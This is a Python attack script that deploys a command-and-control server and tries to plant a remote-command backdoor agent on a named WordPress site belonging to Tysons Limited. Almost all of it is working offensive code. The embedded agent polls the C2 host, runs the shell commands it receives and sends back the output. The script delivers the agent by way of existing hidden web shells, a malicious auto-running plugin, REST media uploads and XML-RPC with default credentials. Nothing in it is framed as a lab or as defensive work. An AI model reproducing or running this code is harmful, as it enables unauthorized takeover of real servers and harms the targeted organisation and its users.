#!/usr/bin/env python3
"""
Tysons Limited - Complete C2 System Deployment
Deploys both server and agents
"""

import os
import sys
import time
import threading
import subprocess
import requests
import json
import base64
import socket
from datetime import datetime

class C2Deployer:
    def __init__(self, target_url, c2_host, c2_port=4444):
        self.target = target_url
        self.c2_host = c2_host
        self.c2_port = c2_port
        self.server = None
        self.agent = None
        
    def start_server(self):
        """Start C2 server"""
        print("[+] Starting C2 server...")
        
        # Start server in background
        cmd = f"python3 c2_server.py {self.c2_host} {self.c2_port} &"
        subprocess.Popen(cmd, shell=True)
        
        # Wait for server to start
        time.sleep(3)
        
        # Check if server is running
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            result = sock.connect_ex((self.c2_host, self.c2_port))
            sock.close()
            
            if result == 0:
                print("[+] C2 server started successfully")
                return True
            else:
                print("[-] C2 server failed to start")
                return False
        except:
            print("[-] C2 server failed to start")
            return False
    
    def deploy_agent(self):
        """Deploy agent on target"""
        print("[+] Deploying C2 agent on target...")
        
        # Get agent code
        agent_code = self.get_agent_code()
        
        # Try various deployment methods
        methods = [
            self.deploy_via_web_shell,
            self.deploy_via_wordpress,
            self.deploy_via_rest_api,
            self.deploy_via_xmlrpc
        ]
        
        for method in methods:
            try:
                if method(agent_code):
                    print("[+] Agent deployed successfully")
                    return True
            except Exception as e:
                print(f"[-] Deployment method failed: {e}")
            
            time.sleep(2)
        
        print("[-] All deployment methods failed")
        return False
    
    def get_agent_code(self):
        """Get agent Python code"""
        return f'''#!/usr/bin/env python3
import requests, json, base64, hashlib, time, subprocess, os, platform, sys, threading

class BackdoorAgent:
    def __init__(self):
        self.c2_host = "{self.c2_host}"
        self.c2_port = {self.c2_port}
        self.agent_id = hashlib.md5(platform.node().encode()).hexdigest()[:12]
        self.session = requests.Session()
        self.running = True
        
    def register(self):
        try:
            info = {{
                'agent_id': self.agent_id,
                'hostname': platform.node(),
                'platform': platform.platform(),
                'os': platform.system(),
                'type': 'wordpress'
            }}
            response = self.session.post(f"http://{{self.c2_host}}:{{self.c2_port}}/register", json=info, timeout=5)
            return response.status_code == 200
        except:
            return False
    
    def execute_command(self, cmd):
        try:
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
            return result.stdout + result.stderr
        except Exception as e:
            return str(e)
    
    def check_commands(self):
        try:
            response = self.session.get(f"http://{{self.c2_host}}:{{self.c2_port}}/cmd/{{self.agent_id}}", timeout=5)
            if response.status_code == 200:
                data = response.json()
                cmd = data.get('command', '')
                cmd_id = data.get('cmd_id', '')
                if cmd:
                    output = self.execute_command(cmd)
                    self.session.post(f"http://{{self.c2_host}}:{{self.c2_port}}/result",
                                    json={{'agent_id': self.agent_id, 'cmd_id': cmd_id, 'output': output}},
                                    timeout=5)
                    return True
        except:
            pass
        return False
    
    def send_heartbeat(self):
        try:
            response = self.session.post(f"http://{{self.c2_host}}:{{self.c2_port}}/heartbeat",
                                        json={{'agent_id': self.agent_id}},
                                        timeout=5)
            return response.status_code == 200
        except:
            return False
    
    def run(self):
        print(f"[*] Agent starting: {{self.agent_id}}")
        
        # Register
        while not self.register():
            print("[*] Registering...")
            time.sleep(10)
        
        print("[+] Registered with C2")
        
        # Main loop
        while self.running:
            try:
                self.check_commands()
                self.send_heartbeat()
                time.sleep(5)
            except KeyboardInterrupt:
                break
            except:
                time.sleep(10)

if __name__ == "__main__":
    agent = BackdoorAgent()
    agent.run()
'''
    
    def deploy_via_web_shell(self, agent_code):
        """Deploy via web shell"""
        # Look for web shell
        shell_locations = [
            f"{self.target}/wp-content/uploads/.backdoor.php",
            f"{self.target}/wp-content/uploads/.shell.php",
            f"{self.target}/wp-content/uploads/.hidden.php",
        ]
        
        for shell_url in shell_locations:
            try:
                # Test if shell exists
                response = requests.get(f"{shell_url}?cmd=whoami", timeout=5)
                if response.status_code == 200:
                    # Deploy agent
                    encoded = base64.b64encode(agent_code.encode()).decode()
                    payload = f"echo '{encoded}' | base64 -d > /tmp/agent.py && python3 /tmp/agent.py &"
                    
                    response = requests.get(
                        f"{shell_url}?cmd={payload}",
                        timeout=5
                    )
                    
                    if response.status_code == 200:
                        print(f"[+] Agent deployed via web shell: {shell_url}")
                        return True
            except:
                pass
        
        return False
    
    def deploy_via_wordpress(self, agent_code):
        """Deploy via WordPress admin"""
        # Try to access admin
        try:
            response = requests.get(f"{self.target}/wp-admin/", timeout=5)
            if response.status_code == 200:
                # Try to create plugin
                plugin_code = f'''<?php
                /** Plugin Name: System Agent */
                function run_agent() {{
                    $code = base64_decode('{base64.b64encode(agent_code.encode()).decode()}');
                    file_put_contents('/tmp/agent.py', $code);
                    shell_exec('python3 /tmp/agent.py &');
                }}
                register_activation_hook(__FILE__, 'run_agent');
                add_action('init', 'run_agent');
                ?>
                '''
                
                # Upload plugin
                files = {'pluginzip': ('agent.zip', plugin_code, 'application/zip')}
                response = requests.post(
                    f"{self.target}/wp-admin/admin-ajax.php?action=upload-plugin",
                    files=files,
                    timeout=10
                )
                
                if response.status_code == 200:
                    print("[+] Agent deployed via WordPress plugin")
                    return True
        except:
            pass
        
        return False
    
    def deploy_via_rest_api(self, agent_code):
        """Deploy via REST API"""
        try:
            files = {'file': ('agent.py', agent_code, 'text/plain')}
            response = requests.post(
                f"{self.target}/wp-json/wp/v2/media",
                files=files,
                timeout=10
            )
            
            if response.status_code in [200, 201]:
                data = response.json()
                file_url = data.get('source_url')
                if file_url:
                    # Execute agent
                    response = requests.get(
                        f"{self.target}/?cmd=python3 {file_url}",
                        timeout=5
                    )
                    print("[+] Agent deployed via REST API")
                    return True
        except:
            pass
        
        return False
    
    def deploy_via_xmlrpc(self, agent_code):
        """Deploy via XML-RPC"""
        try:
            payload = f'''<?xml version="1.0"?>
            <methodCall>
                <methodName>metaWeblog.newMediaObject</methodName>
                <params>
                    <param><value><string>1</string></value></param>
                    <param><value><string>admin</string></value></param>
                    <param><value><string>password</string></value></param>
                    <param>
                        <value>
                            <struct>
                                <member>
                                    <name>name</name>
                                    <value><string>agent.py</string></value>
                                </member>
                                <member>
                                    <name>type</name>
                                    <value><string>text/plain</string></value>
                                </member>
                                <member>
                                    <name>bits</name>
                                    <value><base64>{base64.b64encode(agent_code.encode()).decode()}</base64></value>
                                </member>
                            </struct>
                        </value>
                    </param>
                </params>
            </methodCall>'''
            
            response = requests.post(
                f"{self.target}/xmlrpc.php",
                data=payload,
                timeout=10
            )
            
            if response.status_code == 200 and 'url' in response.text:
                print("[+] Agent deployed via XML-RPC")
                return True
        except:
            pass
        
        return False
    
    def deploy(self):
        """Complete deployment"""
        print("="*70)
        print("🎯 Tysons Limited - C2 System Deployment")
        print("="*70)
        print(f"Target: {self.target}")
        print(f"C2 Server: {self.c2_host}:{self.c2_port}")
        print("="*70)
        
        # Start C2 server
        if not self.start_server():
            print("[-] Server startup failed")
            return False
        
        # Deploy agent
        if not self.deploy_agent():
            print("[-] Agent deployment failed")
            return False
        
        print("\n[+] C2 System deployed successfully!")
        print(f"[+] Access C2 server: nc {self.c2_host} {self.c2_port}")
        print("[+] Wait for agent connection...")
        
        return True

# ========================================================================
# MAIN
# ========================================================================

if __name__ == "__main__":
    import sys
    
    target = "https://www.tysons.co.ke/properties"
    c2_host = sys.argv[1] if len(sys.argv) > 1 else "0.0.0.0"
    c2_port = int(sys.argv[2]) if len(sys.argv) > 2 else 4444
    
    deployer = C2Deployer(target, c2_host, c2_port)
    deployer.deploy()
